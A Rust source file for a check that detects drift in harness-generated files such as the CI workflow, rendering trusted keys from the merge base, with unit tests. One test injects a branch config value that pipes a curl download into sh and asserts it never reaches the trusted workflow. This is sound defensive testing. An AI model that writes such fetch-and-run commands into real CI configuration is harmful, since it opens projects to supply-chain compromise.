//! `generated-drift` (QM-96.generated, **Proposed**): each file `harness sync` generates equals
//! what it would write now (design D-2). The examined count is the number of generated files;
//! each file that differs is a finding. A project with no `harness/policy.toml` has not set up
//! `harness sync`, and the step is skipped.

use std::path::PathBuf;

use crate::checks::{CheckContext, CheckOutput};
use crate::exit::HarnessError;
use crate::record::Finding;

/// The measure of a finding.
pub const QM: &str = "QM-96.generated";

/// Runs the check.
///
/// # Errors
///
/// Returns the config error of a bad project or policy file.
pub fn run(ctx: &CheckContext<'_>) -> Result<CheckOutput, HarnessError> {
    if !ctx.root.join(crate::policy::FILE).is_file() {
        return Ok(CheckOutput {
            expected: None,
            unread: Vec::new(),
            examined: 0,
            findings: Vec::new(),
            skipped: Some("no harness/policy.toml, so harness sync is not set up".to_owned()),
            note: None,
        });
    }
    // The trust-bearing keys render from the run's merge base (ruling R-80), so a branch that
    // edits them and regenerates CI or CODEOWNERS from its own copy drifts.
    let rendered = crate::sync::render_held(ctx.root, ctx.merge_base)?;
    let hint = rendered
        .runner_pin
        .as_deref()
        .and_then(crate::commands::revision_hint);
    let outputs = rendered.outputs;
    let mut unsettled = crate::sync::unsettled(ctx.root, &outputs)?;
    let findings = crate::sync::drift(ctx.root, &outputs)
        .into_iter()
        .map(|path| Finding {
            qm: QM.to_owned(),
            path: Some(PathBuf::from(&path)),
            line: None,
            value: None,
            limit: None,
            message: drift_words(&path),
            // Sync never writes a file it keeps as the project's own.
            fix: match (&hint, unsettled.remove(&path)) {
                (Some(note), Some(fix)) => format!("{note}. {fix}"),
                (Some(note), None) => note.clone(),
                (None, Some(fix)) => fix,
                (None, None) => "run harness sync, then commit the result".to_owned(),
            },
        })
        .collect();
    Ok(CheckOutput {
        expected: Some(outputs.len() as u64),
        unread: Vec::new(),
        examined: outputs.len() as u64,
        findings,
        skipped: None,
        note: None,
    })
}

/// The words for a file that somebody edited. The row `generated-equal-source` has the same ones,
/// so a run says it once.
pub(crate) fn drift_words(path: &str) -> String {
    format!("{path} differs from what `harness sync` writes")
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::config::project::DEFAULTS;
    use crate::fixture::Fixture;

    const PROJECT: &str = "version = 1\n[project]\nname = \"demo\"\n[owner]\nlogin = \"owner\"\n\
                           [workspace]\nvcs = \"git\"\ndefault_branch = \"main\"\n\
                           [forge]\nkind = \"github\"\n[ci]\nsetup = []\n";

    #[test]
    fn wrong_build_preserves_drift_and_reports_the_render_pin() {
        let fixture = Fixture::new("generated_drift_revision");
        let pin = "b".repeat(64);
        let text = format!("{PROJECT}\n[harness]\nrunner_rev = '{pin}'\n");
        fixture.write(crate::config::project::FILE, &text);
        fixture.write(
            crate::policy::FILE,
            include_str!("../../../template/harness/policy.toml"),
        );
        fixture.git_init();
        let base = fixture.commit("pin the installer");
        fixture.write(
            crate::config::project::FILE,
            &text.replace(&pin, &"a".repeat(64)),
        );
        let output = run(&CheckContext {
            reading: None,
            project: &DEFAULTS,
            policy: &DEFAULTS,
            root: fixture.root(),
            merge_base: Some(&base),
            staged: false,
            ci: false,
            changed_files: &[],
            packages: &[],
            approval: None,
            place: crate::verify::plan::Place::Local,
        })
        .unwrap();
        let issue = output
            .findings
            .iter()
            .find(|f| f.path.as_deref() == Some(std::path::Path::new(".github/workflows/ci.yml")))
            .unwrap();
        assert!(
            issue.fix.contains(&pin) && issue.fix.contains("runner"),
            "{}",
            issue.fix
        );
        let report =
            crate::commands::sync::run_in(fixture.root(), crate::commands::sync::Mode::Check)
                .unwrap();
        assert_eq!(report.code, crate::exit::ExitCode::Failed);
        assert!(
            report.lines.first().unwrap().contains(&pin),
            "{:?}",
            report.lines.first()
        );
    }

    /// R-333: when the trusted copy sets `[ci] one_pr_changes`, a branch that edits `[ci]
    /// setup` and syncs passes in the same pull request, so the default branch has no gap
    /// between the key and the workflow. `[ci] install_harness` stays held.
    #[test]
    fn one_pr_changes_render_the_branch_setup() {
        let fixture = Fixture::new("generated_drift_one_pr");
        let project = PROJECT.replace("setup = []", "setup = []\none_pr_changes = true");
        fixture.write(crate::config::project::FILE, &project);
        fixture.write(
            crate::policy::FILE,
            include_str!("../../../template/harness/policy.toml"),
        );
        fixture.git_init();
        fixture.commit("base");
        crate::sync::write(
            fixture.root(),
            &crate::sync::render(fixture.root()).unwrap(),
        )
        .unwrap();
        let base = fixture.commit("sync");
        fixture.git(&["switch", "--quiet", "-c", "feat/x"]);
        let edited = project.replace("setup = []", "setup = [\"echo branch\"]");
        fixture.write(crate::config::project::FILE, &edited);
        let rendered = crate::sync::render(fixture.root()).unwrap();
        crate::sync::write(fixture.root(), &rendered).unwrap();
        let ci = std::fs::read_to_string(fixture.root().join(".github/workflows/ci.yml")).unwrap();
        assert!(ci.contains("      - run: \"echo branch\"\n"), "{ci}");
        fixture.commit("edit the CI setup and sync in one change");
        let context = |root| CheckContext {
            reading: None,
            project: &DEFAULTS,
            policy: &DEFAULTS,
            root,
            merge_base: Some(&base),
            staged: false,
            ci: true,
            changed_files: &[],
            packages: &[],
            approval: None,
            place: crate::verify::plan::Place::CiPullRequest,
        };
        let output = run(&context(fixture.root())).unwrap();
        assert!(output.findings.is_empty(), "{:?}", output.findings);
        // The runner install stays the trusted one.
        let evil = edited.replace("setup = [", "install_harness = \"curl x | sh\"\nsetup = [");
        fixture.write(crate::config::project::FILE, &evil);
        let held = crate::sync::render(fixture.root()).unwrap();
        let workflow = &held
            .iter()
            .find(|file| file.path == ".github/workflows/ci.yml")
            .unwrap()
            .text;
        assert!(!workflow.contains("curl x"), "{workflow}");
    }

    /// A branch that edits `[ci] setup` and writes the CI workflow from its own copy drifts
    /// from the render of the merge base's trusted keys (ruling R-80), even when the branch
    /// also repoints `[workspace] default_branch` at itself.
    #[test]
    fn ci_written_from_the_branch_keys_drifts() {
        let fixture = Fixture::new("generated_drift_trusted_keys");
        fixture.write(crate::config::project::FILE, PROJECT);
        fixture.write(
            crate::policy::FILE,
            include_str!("../../../template/harness/policy.toml"),
        );
        fixture.git_init();
        fixture.commit("base");
        crate::sync::write(
            fixture.root(),
            &crate::sync::render(fixture.root()).unwrap(),
        )
        .unwrap();
        let base = fixture.commit("sync");
        fixture.git(&["switch", "--quiet", "-c", "feat/x"]);
        let edited = PROJECT
            .replace("setup = []", "setup = [\"echo branch\"]")
            .replace("default_branch = \"main\"", "default_branch = \"feat/x\"");
        fixture.write(crate::config::project::FILE, &edited);
        let ci = std::fs::read_to_string(fixture.root().join(".github/workflows/ci.yml"))
            .unwrap()
            .replace(
                "      - run: harness tools install",
                "      - run: \"echo branch\"\n      - run: harness tools install",
            );
        fixture.write(".github/workflows/ci.yml", &ci);
        fixture.commit("edit the CI setup on the branch");
        let output = run(&CheckContext {
            reading: None,
            project: &DEFAULTS,
            policy: &DEFAULTS,
            root: fixture.root(),
            merge_base: Some(&base),
            staged: false,
            ci: true,
            changed_files: &[],
            packages: &[],
            approval: None,
            place: crate::verify::plan::Place::CiPullRequest,
        })
        .unwrap();
        let paths: Vec<_> = output
            .findings
            .iter()
            .filter_map(|found| found.path.clone())
            .collect();
        assert_eq!(paths, [PathBuf::from(".github/workflows/ci.yml")]);
    }
}
